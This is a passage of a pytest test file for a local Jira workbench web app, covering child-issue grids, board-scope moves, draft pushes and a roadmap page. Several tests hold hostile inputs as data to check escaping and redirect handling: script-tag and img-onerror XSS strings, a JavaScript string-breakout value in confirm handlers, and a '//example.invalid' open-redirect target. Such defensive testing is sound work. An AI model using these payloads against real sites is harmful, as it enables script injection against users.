    assert 'href="/items/new?project=SAT&amp;epic=SAT-1&amp;return_to=%2Fitems%2FSAT-1"' in response.text


def _write_parent_with_child(tmp_path: Path, *, parent_type: dict | None = None) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "The epic",
                "issuetype": parent_type or {"name": "Epic"},
                "status": {"name": "Open"},
            },
        },
    )
    write_json(
        tmp_path / "components/compA/SAT-2/issue.json",
        {
            "key": "SAT-2",
            "fields": {
                "summary": "First child",
                "issuetype": {"name": "Story"},
                "status": {"name": "In Progress"},
                "parent": {"key": "SAT-1"},
            },
        },
    )
    build_manifest(tmp_path)


def test_item_detail_page_children_grid_rows_are_inline_editable_and_return_to_parent(tmp_path: Path) -> None:
    _write_parent_with_child(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/items/SAT-1")

    children_table = response.text[response.text.index('<table class="items-table children-table"') :]
    children_table = children_table[: children_table.index("</table>")]
    # Same row editors the Items list uses, posting to the child's own routes.
    assert 'action="/items/SAT-2/fields"' in children_table
    assert 'action="/items/SAT-2/status"' in children_table
    assert '<input type="hidden" name="return_to" value="/items/SAT-1">' in children_table
    # The shared option templates and pill-select script the rows depend on.
    assert '<template id="tpl-t0">' in response.text
    assert "function jiraWbPillPopulate" in response.text
    assert response.text.count("function jiraWbPillPopulate") == 1
    assert "jiraWbRestoreListScroll" in response.text


def test_children_grid_row_edit_redirects_back_to_parent_detail_page(tmp_path: Path) -> None:
    _write_parent_with_child(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    result = client.post(
        "/items/SAT-2/fields",
        data={"field": "summary", "value": "Renamed child", "return_to": "/items/SAT-1"},
    )

    assert result.history[0].status_code == 303
    assert result.url.path == "/items/SAT-1"
    assert result.url.params["flash"] == "Saved summary"
    assert "Renamed child" in result.text


def test_item_detail_page_children_grid_is_read_only_for_a_read_only_project(tmp_path: Path) -> None:
    _write_parent_with_child(tmp_path)
    write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True),))
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/items/SAT-1")

    children_table = response.text[response.text.index('<table class="items-table children-table"') :]
    children_table = children_table[: children_table.index("</table>")]
    assert "First child" in children_table
    assert 'action="/items/SAT-2/fields"' not in children_table
    assert "/items/new?" not in response.text[response.text.index("<label>Children (") :][:400]
    assert "<script>" not in response.text


def test_item_detail_page_omits_children_section_for_a_childless_subtask(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-5/issue.json",
        {
            "key": "SAT-5",
            "fields": {
                "summary": "A sub-task",
                "issuetype": {"name": "Sub-task", "subtask": True},
                "status": {"name": "Open"},
            },
        },
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/items/SAT-5")

    assert "Children (" not in response.text


def _write_story_with_subtask(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-10/issue.json",
        {
            "key": "SAT-10",
            "fields": {"summary": "Parent story", "issuetype": {"name": "Story"}, "status": {"name": "To Do"}},
        },
    )
    write_json(
        tmp_path / "components/compA/SAT-11/issue.json",
        {
            "key": "SAT-11",
            "fields": {
                "summary": "Its sub-task",
                "issuetype": {"name": "Sub-task", "subtask": True},
                "status": {"name": "In Progress"},
                "assignee": {"displayName": "Alex Doe"},
                "parent": {"key": "SAT-10"},
            },
        },
    )
    write_json(
        tmp_path / "components/compA/SAT-12/issue.json",
        {
            "key": "SAT-12",
            "fields": {"summary": "Unrelated task", "issuetype": {"name": "Task"}, "status": {"name": "To Do"}},
        },
    )
    build_manifest(tmp_path)


def test_items_page_lists_subtask_directly_under_its_parent(tmp_path: Path) -> None:
    _write_story_with_subtask(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    # Default sort is key descending, which would put SAT-11 between SAT-12 and SAT-10.
    response = client.get("/")

    order = [response.text.index(f'<a href="/items/{key}">{key}</a>') for key in ("SAT-12", "SAT-10", "SAT-11")]
    assert order == sorted(order)
    assert '<tr class="subtask-row">' in response.text
    # The sub-task type icon already shows the nesting; no extra marker.
    assert "↳</span><a" not in response.text


def test_items_page_subtask_stays_under_parent_across_swimlanes(tmp_path: Path) -> None:
    _write_story_with_subtask(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    # Only the sub-task has an assignee: it still follows its unassigned
    # parent, and no separate "Alex Doe" lane opens for it.
    response = client.get("/", params={"swimlane": "assignee"})

    assert ">Alex Doe</td>" not in response.text
    assert response.text.count('class="swimlane-header"') == 1
    lane_header = response.text.index('class="swimlane-header"')
    parent_row = response.text.index('<a href="/items/SAT-10">SAT-10</a>')
    subtask_row = response.text.index('<a href="/items/SAT-11">SAT-11</a>')
    assert lane_header < parent_row < subtask_row


def _scope_list_client(tmp_path: Path) -> TestClient:
    from jira_workbench.db import recompute_board_membership

    client = _synced_client(tmp_path, _pushable_config())
    _write_position_board_cache(tmp_path, backlog_keys=["SAT-1"], board_keys=["SAT-2"])
    cache = read_json(tmp_path / "meta/SAT/boards.json")
    cache["boards"][0]["predicate"] = {"op": "eq", "field": "project", "value": "SAT"}
    write_json(tmp_path / "meta/SAT/boards.json", cache)
    recompute_board_membership(tmp_path)
    return client


def test_items_page_any_scope_shows_scope_pill_per_row(tmp_path: Path) -> None:
    client = _scope_list_client(tmp_path)

    response = client.get("/", params={"board": "SAT board", "active": ""})

    assert "<th>Scope</th>" in response.text
    sat1_form = response.text[response.text.index('action="/items/SAT-1/board-scope"') :][:900]
    assert '<input type="hidden" name="board" value="SAT board">' in sat1_form
    assert '<input type="hidden" name="target_scope" value="backlog">' in sat1_form
    assert "<span>Backlog</span>" in sat1_form
    sat2_form = response.text[response.text.index('action="/items/SAT-2/board-scope"') :][:900]
    assert '<input type="hidden" name="target_scope" value="active">' in sat2_form
    # Section headers span the extra column.
    assert 'colspan="10"' in response.text


@pytest.mark.parametrize("scope,key", [("backlog", "SAT-1"), ("active", "SAT-2")])
@pytest.mark.parametrize("swimlane", ["none", "component", "version"])
def test_items_page_keeps_scope_pill_when_scope_filtered(
    tmp_path: Path, scope: str, key: str, swimlane: str,
) -> None:
    client = _scope_list_client(tmp_path)
    response = client.get("/", params={
        "board": "SAT board", "board_scope": scope, "active": "", "swimlane": swimlane,
    })
    assert "<th>Scope</th>" in response.text
    form = response.text.split(f'action="/items/{key}/board-scope"', 1)[1].split("</form>", 1)[0]
    assert f'name="target_scope" value="{scope}"' in form
    assert f"<span>{scope.title()}</span>" in form
    assert f"board_scope={scope}" in form
    assert 'name="board" value="SAT board"' in form
    if swimlane != "none":
        assert 'colspan="10"' in response.text


@pytest.mark.parametrize("board", ["", "Modified Items"])
def test_items_page_hides_scope_pill_without_a_selected_board(tmp_path: Path, board: str) -> None:
    client = _scope_list_client(tmp_path)
    response = client.get("/", params={"active": "", "board": board})
    assert "<th>Scope</th>" not in response.text
    assert "/board-scope" not in response.text


@pytest.mark.parametrize("current,target,key", [("backlog", "active", "SAT-1"), ("active", "backlog", "SAT-2")])
def test_scope_pill_moves_issue_out_of_filtered_scope(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, current: str, target: str, key: str,
) -> None:
    client = _scope_list_client(tmp_path)
    fake = BoardPositionJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)
    return_to = f"/?board=SAT+board&board_scope={current}&active=&swimlane=component"
    before = client.get(return_to)
    assert f'action="/items/{key}/board-scope"' in before.text
    result = client.post(f"/items/{key}/board-scope", data={
        "project": "SAT", "board": "SAT board", "target_scope": target, "return_to": return_to,
    })
    assert result.url.params["board_scope"] == current
    assert result.url.params["swimlane"] == "component"
    assert result.url.params["flash"] == f"Moved {key} to {target.title()}"
    assert f'<a href="/items/{key}">{key}</a>' not in result.text
    assert len(fake.move_calls) == 1
    assert fake.rank_calls == []


@pytest.mark.parametrize("scope", ["active", "backlog"])
def test_scope_filtered_read_only_rows_show_scope_without_move_form(tmp_path: Path, scope: str) -> None:
    client = _scope_list_client(tmp_path)
    write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True),))
    response = client.get("/", params={"board": "SAT board", "board_scope": scope, "active": ""})
    assert "<th>Scope</th>" in response.text
    assert f'<td class="pill-select-row-cell">{scope.title()}</td>' in response.text
    assert "/board-scope" not in response.text


def test_post_item_board_scope_moves_issue_and_returns_to_list(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = _scope_list_client(tmp_path)
    fake = BoardPositionJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)
    return_to = "/?board=SAT+board&active="

    result = client.post(
        "/items/SAT-1/board-scope",
        data={"project": "SAT", "board": "SAT board", "target_scope": "active", "return_to": return_to},
    )

    assert result.history[0].status_code == 303
    assert result.url.params["flash"] == "Moved SAT-1 to Active"
    assert fake.move_calls == [("board", "rest/agile/1.0/board/32/issue", {"issues": ["SAT-1"]})]
    assert fake.rank_calls == []
    board = read_json(tmp_path / "meta/SAT/boards.json")["boards"][0]
    assert "SAT-1" in board["boardKeys"]
    assert "SAT-1" not in board["backlogKeys"]
    # The re-rendered list shows the new scope on the pill.
    sat1_form = result.text[result.text.index('action="/items/SAT-1/board-scope"') :][:900]
    assert '<input type="hidden" name="target_scope" value="active">' in sat1_form


def test_post_item_board_scope_same_scope_is_a_no_op(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _scope_list_client(tmp_path)
    fake = BoardPositionJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    result = client.post(
        "/items/SAT-1/board-scope",
        data={"project": "SAT", "board": "SAT board", "target_scope": "backlog"},
    )

    assert result.url.params["flash"] == "SAT-1 is already in Backlog"
    assert fake.move_calls == []


def test_post_item_board_scope_rejects_unknown_scope(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _scope_list_client(tmp_path)
    fake = BoardPositionJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    result = client.post(
        "/items/SAT-1/board-scope",
        data={"project": "SAT", "board": "SAT board", "target_scope": "sprint"},
    )

    assert result.url.params["flash_kind"] == "error"
    assert fake.move_calls == []


def test_serve_announces_shutdown_on_ctrl_c_and_stops_background_sync(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    import signal

    from jira_workbench import server as server_module

    class FakeSync:
        def __init__(self) -> None:
            self.events: list[str] = []

        def start(self) -> None:
            self.events.append("start")

        def stop(self) -> None:
            self.events.append("stop")

    def fake_run(self: object, sockets: object = None) -> None:
        # What uvicorn's own signal handler calls on Ctrl+C, twice.
        self.handle_exit(signal.SIGINT, None)  # type: ignore[attr-defined]
        self.handle_exit(signal.SIGINT, None)  # type: ignore[attr-defined]
        assert self.should_exit and self.force_exit  # type: ignore[attr-defined]

    monkeypatch.setattr(server_module._AnnouncingServer, "run", fake_run)
    sync = FakeSync()

    server_module.serve(tmp_path, "127.0.0.1", 8765, WorkbenchConfig(), background_sync=sync)

    out = capsys.readouterr().out
    assert "Serving Jira Workbench at http://127.0.0.1:8765 (Ctrl+C to stop)" in out
    assert "Shutting down Jira Workbench... (Ctrl+C again to force)" in out
    assert "Forcing shutdown..." in out
    assert out.index("Shutting down") < out.index("Stopping background refresh...") < out.index("Jira Workbench stopped.")
    assert sync.events == ["start", "stop"]



@pytest.mark.parametrize('name', ["Bob's release", "'+(globalThis.injected=true)+'", '"\\\n</script>'])
def test_metadata_confirmation_handlers_encode_names_as_javascript_strings(name: str) -> None:
    from jira_workbench.server import _versions_rows, _boards_rows_with_actions, _labels_rows
    pages = [
        (_versions_rows([{'id': '1', 'name': name}], 'SAT'), f'Delete version {name}? This cannot be undone.'),
        (_boards_rows_with_actions([{'name': name, 'kind': 'local'}], 'SAT'), f'Delete local board {name}?'),
        (_labels_rows([(name, 1)], 'SAT'), f'Delete label {name} from 1 issue(s) and push them now?'),
    ]
    for markup, message in pages:
        handler = html.unescape(re.search(r'onsubmit="([^"]+)"', markup).group(1))
        assert handler.startswith('return confirm(') and handler.endswith(')')
        # JSON string literals form valid JavaScript expressions while keeping
        # every apostrophe/quote/backslash inside the data rather than code.
        assert json.loads(handler[len('return confirm('):-1]) == message


@pytest.mark.parametrize('submitted_project', ['SAT', 'OTHER'])
def test_scope_pill_cannot_bypass_read_only_or_issue_project(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, submitted_project: str
) -> None:
    client = _scope_list_client(tmp_path)
    write_project_registry(tmp_path, (ProjectSettings(key='SAT', read_only=True),))
    monkeypatch.setattr(jira_workbench.service, 'jira_api_client',
                        lambda config: pytest.fail('unexpected Jira call'))
    result = client.post('/items/SAT-1/board-scope', data={
        'project': submitted_project, 'board': 'SAT board', 'target_scope': 'active',
        'return_to': '//example.invalid',
    }, follow_redirects=False)
    assert result.status_code == 303
    assert result.headers['location'].startswith('/items/SAT-1?')
    assert 'flash_kind=error' in result.headers['location']


class BlockingJiraClient(FakeJiraClient):
    """SAT-1 is blocked by SAT-2 (a Jira "Blocks" link)."""

    def get_issue(self, issue_id_or_key: str, *args: Any, **kwargs: Any) -> Any:
        issue = super().get_issue(issue_id_or_key, *args, **kwargs)
        if issue_id_or_key == "SAT-1":
            issue["fields"]["issuelinks"] = [
                {
                    "type": {"name": "Blocks", "inward": "is blocked by", "outward": "blocks"},
                    "inwardIssue": {"key": "SAT-2", "fields": {"summary": "Summary for SAT-2"}},
                }
            ]
        return issue


def _roadmap_client(tmp_path: Path, *, boards: list[dict[str, Any]] | None = None) -> TestClient:
    from jira_workbench.db import recompute_board_membership

    sync_project(
        SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path),
        BlockingJiraClient(),
        progress=None,
    )
    if boards is not None:
        write_json(tmp_path / "meta/SAT/boards.json", {"project": "SAT", "boards": boards})
        recompute_board_membership(tmp_path)
    config = WorkbenchConfig(projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),))
    return TestClient(create_app(tmp_path, config))


def _roadmap_board(name: str, board_keys: list[str], board_id: int = 32) -> dict[str, Any]:
    return {
        "id": board_id,
        "name": name,
        "type": "simple",
        "jql": "project = SAT",
        "predicate": {"op": "eq", "field": "project", "value": "SAT"},
        "unsupportedReason": None,
        "boardKeys": board_keys,
        "backlogKeys": [],
    }


def test_roadmap_page_orders_by_rank_but_puts_a_blocked_issue_after_its_blocker(tmp_path: Path) -> None:
    # Rank says SAT-1 first, but SAT-1 is blocked by SAT-2 -- SAT-2 must be #1.
    client = _roadmap_client(tmp_path, boards=[_roadmap_board("SAT board", ["SAT-1", "SAT-2"])])

    response = client.get("/roadmap")

    assert response.status_code == 200
    text = response.text
    assert '<a href="/roadmap" class="active">Roadmap</a>' in text
    assert re.search(r'roadmap-pos">1\.</span>.*?<a href="/items/SAT-2">', text, re.S)
    assert re.search(r'roadmap-pos">2\.</span>.*?<a href="/items/SAT-1">', text, re.S)
    assert 'blocked by <a href="/items/SAT-2"' in text
    # SAT-1's parent SAT-100 isn't synced: shown as a context group header from the
    # child's own epicSummary.
    assert "Feature Epic" in text
    assert "(not on this roadmap)" in text


def test_roadmap_page_selects_the_requested_board(tmp_path: Path) -> None:
    client = _roadmap_client(
        tmp_path,
        boards=[_roadmap_board("A board", ["SAT-1"], 1), _roadmap_board("B board", ["SAT-2"], 2)],
    )

    response = client.get("/roadmap", params={"board": "B board"})

    assert '<option value="2" selected>B board</option>' in response.text


def test_roadmap_page_without_cached_boards_explains_how_to_get_them(tmp_path: Path) -> None:
    client = _roadmap_client(tmp_path)

    response = client.get("/roadmap")

    assert response.status_code == 200
    assert "jira-wb meta refresh --boards" in response.text
# ---- Draft issues -----------------------------------------------------------------------------

from jira_workbench.shadow import all_draft_keys, create_draft, load_draft  # noqa: E402
from test_shadow import DraftJiraClient  # noqa: E402


def _draft(tmp_path: Path, **fields: Any) -> str:
    return str(create_draft(tmp_path, project="SAT", fields=fields, component_field="customfield_10071")["key"])


def test_post_new_issue_save_as_draft_stages_locally_without_contacting_jira(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = _synced_client(tmp_path, _pushable_config())

    def no_jira(_config: object) -> object:
        raise AssertionError("Save as draft must not build a Jira client")

    monkeypatch.setattr(jira_workbench.service, "jira_api_client", no_jira)

    response = client.post(
        "/items/new",
        data={
            "project": "SAT",
            "type": "Story",
            "summary": "Drafted story",
            "description": "Details",
            "priority": "High",
            "version": "(none)",
            "labels": "a, b",
            "parent": "SAT-1",
            "action": "draft",
            "return_to": "/?project=SAT",
        },
        follow_redirects=False,
    )

    assert response.status_code == 303
    location = response.headers["location"]
    assert location.startswith("/items/push-review?")
    assert "DRAFT-1+saved+as+a+draft" in location
    assert load_draft(tmp_path, "DRAFT-1")["fields"] == {  # type: ignore[index]
        "type": "Story",
        "summary": "Drafted story",
        "description": "Details",
        "priority": "High",
        "parent": "SAT-1",
        "labels": ["a", "b"],
    }


def test_new_issue_page_offers_save_as_draft(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = AgileCreateJiraClient({"Task": {"summary": {}, "description": {}}}, new_key="SAT-999")
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.get("/items/new", params={"project": "SAT", "type": "Task"})

    assert 'name="action" value="draft"' in response.text
    assert "Save as draft" in response.text


def test_push_review_page_lists_drafts_with_a_discard_button(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    epic = _draft(tmp_path, type="Epic", summary="Migrate <sandboxes>", description="Line 1\nLine 2")
    _draft(tmp_path, type="Story", summary="Pilot", parent=epic, priority="High")

    response = client.get("/items/push-review", params={"return_to": "/?project=SAT"})

    assert response.status_code == 200
    assert "2 draft(s) will be created as new issues" in response.text
    assert "DRAFT-1 — new SAT issue: Migrate &lt;sandboxes&gt;" in response.text
    assert "<tr><th>Parent</th><td>DRAFT-1</td></tr>" in response.text
    assert "<pre>Line 1\nLine 2</pre>" in response.text
    assert 'action="/items/drafts/DRAFT-2/discard"' in response.text
    assert "Push 2 to Jira" in response.text


def test_items_page_review_button_counts_drafts(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    _draft(tmp_path, type="Epic", summary="Drafted")

    response = client.get("/")

    assert "Review &amp; push 1 draft</a>" in response.text


def test_post_discard_draft_removes_it_and_refuses_a_draft_with_children(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    epic = _draft(tmp_path, type="Epic", summary="Parent")
    child = _draft(tmp_path, type="Story", summary="Child", parent=epic)

    refused = client.post(f"/items/drafts/{epic}/discard", data={"return_to": "/"}, follow_redirects=False)
    assert "flash_kind=error" in refused.headers["location"]
    assert all_draft_keys(tmp_path) == [epic, child]

    client.post(f"/items/drafts/{child}/discard", data={"return_to": "/"}, follow_redirects=False)
    response = client.post(f"/items/drafts/{epic}/discard", data={"return_to": "/"}, follow_redirects=False)
    assert "DRAFT-1+discarded" in response.headers["location"]
    assert all_draft_keys(tmp_path) == []


def test_post_push_all_creates_drafts_parent_first(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    story = _draft(tmp_path, type="Story", summary="Child")
    epic = _draft(tmp_path, type="Epic", summary="Parent")
    set_field(tmp_path, story, "parent", epic)
    jira = DraftJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: jira)

    response = client.post("/items/push-all", data={"return_to": "/"}, follow_redirects=False)

    assert "2+pushed" in response.headers["location"]
    assert [fields["summary"] for fields in jira.created] == ["Parent", "Child"]
    assert jira.created[1]["parent"] == {"key": "SAT-1000"}
    assert all_draft_keys(tmp_path) == []


@pytest.mark.parametrize("scope", ["active", "backlog"])
def test_saved_draft_keeps_and_applies_board_placement(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, scope: str) -> None:
    import jira_workbench.metadata as metadata

    client = _synced_client(tmp_path, _pushable_config())
    write_json(tmp_path / "meta/SAT/boards.json", {"boards": [{"id": 7, "name": "Team"}]})
    def no_jira(_config: object) -> object:
        raise AssertionError("draft save must stay offline")
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", no_jira)
    response = client.post("/items/new", data={
        "project": "SAT", "type": "Story", "summary": "Board child", "description": "Details",
        "board": "Team", "target_scope": scope, "action": "draft",
    }, follow_redirects=False)
    assert "saved+as+a+draft" in response.headers["location"]
    assert load_draft(tmp_path, "DRAFT-1")["placement"] == {"boardId": 7, "scope": scope}
    assert f"Board 7: {scope}" in client.get("/items/push-review").text
    events = []
    monkeypatch.setattr(metadata, "move_issue_to_backlog", lambda c, b, k: events.append(("backlog", b, k)))
    monkeypatch.setattr(metadata, "move_issue_to_board", lambda c, b, k: events.append(("active", b, k)))
    monkeypatch.setattr(metadata, "refresh_boards_api", lambda *a, **kw: None)
    jira = DraftJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: jira)
    response = client.post("/items/push-all", follow_redirects=False)
    assert "flash_kind=success" in response.headers["location"]
    assert events == [(scope, 7, "SAT-1000")]


def test_push_all_orders_cross_project_draft_parent_before_child(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    set_field(tmp_path, "SAT-1", "summary", "Existing change")
    parent = str(create_draft(tmp_path, project="PLAT", fields={"type": "Epic", "summary": "Parent"})["key"])
    _draft(tmp_path, type="Story", summary="Child", parent=parent)
    jira = DraftJiraClient(updated=str(load_shadow(tmp_path, "SAT-1")["baseUpdated"]))
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: jira)
    response = client.post("/items/push-all", follow_redirects=False)
    assert "3+pushed" in response.headers["location"]
    assert "flash_kind=success" in response.headers["location"]
    assert [f["summary"] for f in jira.created] == ["Parent", "Child"]
    assert jira.created[1]["parent"] == {"key": "SAT-1000"}
    assert all_draft_keys(tmp_path) == []


def test_web_draft_push_displays_deferred_update_errors(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    class RejectUpdate(DraftJiraClient):
        def update_issue_field(self, key: str, fields: dict[str, Any], notify_users: bool = True) -> None:
            raise RuntimeError("Version rejected")

    client = _synced_client(tmp_path, _pushable_config())
    _draft(tmp_path, type="Story", summary="Child", fixVersion="missing")
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: RejectUpdate())
    response = client.post("/items/push-all", follow_redirects=False)
    location = response.headers["location"]
    assert "flash_kind=error" in location
    assert "created+SAT-1000" in location
    assert "Version+rejected" in location


def test_web_push_displays_errors_even_if_failure_count_is_zero(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from jira_workbench.shadow import PushResult

    client = _synced_client(tmp_path, _pushable_config())
    _draft(tmp_path, type="Story", summary="Child")
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: DraftJiraClient())
    monkeypatch.setattr(jira_workbench.server, "push_shadows", lambda *a, **kw: PushResult(1, 0, 0, 0, ("created SAT-1000, update failed",)))
    location = client.post("/items/push-all", follow_redirects=False).headers["location"]
    assert "flash_kind=error" in location
    assert "created+SAT-1000" in location


def test_roadmap_renders_work_positions_in_strict_order_across_parents() -> None:
    from jira_workbench.roadmap import build_roadmap
    from jira_workbench.server import render_roadmap_page
    from test_roadmap import _item, _board

    items = [_item("SAT-1", parent="E1"), _item("SAT-2", parent="E2"), _item("SAT-3", parent="E1", blocked_by=["SAT-2"])]
    text = render_roadmap_page([], None,
                               build_roadmap(items, _board(["SAT-1", "SAT-2", "SAT-3"])), include_done=False)
    assert re.findall(r'roadmap-pos">(\d+)\.', text) == ["1", "2", "3"]
    assert text.index('href="/items/SAT-2"') < text.index('href="/items/SAT-3"')
    assert "E1" in text and "E2" in text


def test_roadmap_selects_same_name_boards_by_id(tmp_path: Path) -> None:
    client = _roadmap_client(tmp_path, boards=[
        _roadmap_board("Team", ["SAT-1", "SAT-2"], 1),
        _roadmap_board("Team", ["SAT-2", "SAT-1"], 2),
    ])
    text = client.get("/roadmap", params={"board": "2"}).text
    assert '<option value="1">Team (#1)</option>' in text
    assert '<option value="2" selected>Team (#2)</option>' in text


def test_roadmap_warns_when_rank_cache_is_unavailable(tmp_path: Path) -> None:
    board = _roadmap_board("Team", [], 1)
    board["boardKeys"] = None
    text = _roadmap_client(tmp_path, boards=[board]).get("/roadmap").text
    assert "rank data is unavailable" in text
    assert 'href="/items/SAT-1"' in text


def test_roadmap_escapes_issue_and_board_content() -> None:
    from jira_workbench.roadmap import build_roadmap
    from jira_workbench.server import render_roadmap_page
    from test_roadmap import _item, _board

    item = _item("SAT-1", parent="SAT-100") | {"summary": '<script>alert("task")</script>', "epicSummary": '<img src=x onerror="bad()">'}
    board = _board(["SAT-1"]) | {"name": '<script>alert("board")</script>'}
    item["boards"] = [board["name"]]
    text = render_roadmap_page([board], "1", build_roadmap([item], board), include_done=False)
    assert '<script>alert(' not in text
    assert '<img src=x' not in text
    assert '&lt;script&gt;' in text
    assert '&lt;img src=x' in text


def test_roadmap_version_picker_filters_multiple_versions_and_preserves_controls(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from test_roadmap import _item

    client = _roadmap_client(tmp_path, boards=[_roadmap_board("Team", ["SAT-1", "SAT-2", "SAT-3", "SAT-4"])])
    items = [_item("SAT-1") | {"project": "SAT", "fixVersions": ["v1"]},
             _item("SAT-2") | {"project": "SAT", "fixVersions": ["v2"]},
             _item("SAT-3") | {"project": "SAT", "fixVersions": ["v1", "v2"]},
             _item("SAT-4") | {"project": "SAT", "fixVersions": ["v3"]}]
    monkeypatch.setattr(jira_workbench.server, "all_items", lambda *a: items)
    from jira_workbench.metadata import cache_versions
    cache_versions(tmp_path, "SAT", [{"id": "101", "name": "Future"}, {"id": "102", "name": "Released", "released": True},
                                     {"id": "103", "name": "v1"}, {"id": "104", "name": "v2"}])
    cache_versions(tmp_path, "OTHER", [{"id": "201", "name": "Other project only"}])
    response = client.get("/roadmap", params=[("board", "32"), ("done", "1"), ("fixVersion", "v1"), ("fixVersion", "v2")])
    assert response.status_code == 200
    text = response.text
    assert re.findall(r'roadmap-pos">\d+\.</span>.*?<a href="/items/([^"]+)">', text, re.S) == ["SAT-1", "SAT-2", "SAT-3"]
    assert 'name="fixVersion" value="v1" checked' in text
    assert 'name="fixVersion" value="v2" checked' in text
    assert 'name="done" value="1" onchange="this.form.submit()" checked' in text
    assert '<option value="32" selected>' in text
    assert 'href="/roadmap?board=32&amp;done=1">All versions</a>' in text
    assert "Future" in text and 'name="fixVersion" value="Released"' not in text
    assert "Other project only" not in text
    assert "Versions: v1, v2" in text
    single = client.get("/roadmap", params={"board": "32", "fixVersion": "v2"}).text
    assert re.findall(r'roadmap-pos">\d+\.</span>.*?<a href="/items/([^"]+)">', single, re.S) == ["SAT-2", "SAT-3"]


def test_roadmap_unversioned_and_unknown_selection_have_clear_empty_state(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from test_roadmap import _item

    client = _roadmap_client(tmp_path, boards=[_roadmap_board("Team", ["SAT-1", "SAT-2"])])
    monkeypatch.setattr(jira_workbench.server, "all_items", lambda *a: [
        _item("SAT-1") | {"project": "SAT", "fixVersions": ["v1"]},
        _item("SAT-2") | {"project": "SAT"},
    ])
    text = client.get("/roadmap", params={"fixVersion": "(none)"}).text
    assert re.findall(r'roadmap-pos">\d+\.</span>.*?<a href="/items/([^"]+)">', text, re.S) == ["SAT-2"]
    assert '> No version</label>' in text
    text = client.get("/roadmap", params={"fixVersion": "not-on-this-board"}).text
    assert "No open tasks match the selected versions on this board" in text
    assert 'name="fixVersion" value="not-on-this-board"' not in text
    assert "Some selected versions are unavailable" in text


def test_roadmap_version_names_with_commas_and_html_are_kept_whole_and_escaped(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from test_roadmap import _item

    version = 'Release, <img src=x onerror="bad()"> & green'
    client = _roadmap_client(tmp_path, boards=[_roadmap_board("Team", ["SAT-1"])])
    from jira_workbench.metadata import cache_versions
    cache_versions(tmp_path, "SAT", [{"id": "101", "name": version}])
    monkeypatch.setattr(jira_workbench.server, "all_items", lambda *a: [
        _item("SAT-1") | {"project": "SAT", "fixVersions": [version]},
    ])
    text = client.get("/roadmap", params={"fixVersion": version}).text
    assert '<img src=x' not in text
    assert '&lt;img src=x' in text and '&amp; green' in text
    assert 'value="Release, &lt;img src=x onerror=&quot;bad()&quot;&gt; &amp; green" checked' in text
    assert 'href="/items/SAT-1"' in text


@pytest.mark.parametrize("released,archived", [(True, False), (False, True), (True, True)])
def test_roadmap_version_picker_excludes_inactive_versions_even_from_issues_and_urls(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, released: bool, archived: bool,
) -> None:
    from jira_workbench.metadata import cache_versions
    from test_roadmap import _item

    client = _roadmap_client(tmp_path, boards=[_roadmap_board("Team", ["SAT-1", "SAT-2"])])
    cache_versions(tmp_path, "SAT", [
        {"id": "101", "name": "Planned", "released": False, "archived": False},
        {"id": "102", "name": "Inactive", "released": released, "archived": archived},
    ])
    monkeypatch.setattr(jira_workbench.server, "all_items", lambda *a: [
        _item("SAT-1") | {"project": "SAT", "fixVersions": ["Inactive"]},
        _item("SAT-2") | {"project": "SAT", "fixVersions": ["Planned", "Unknown"]},
    ])
    text = client.get("/roadmap").text
    assert 'name="fixVersion" value="Planned"' in text
    assert 'name="fixVersion" value="Inactive"' not in text
    assert 'name="fixVersion" value="Unknown"' not in text

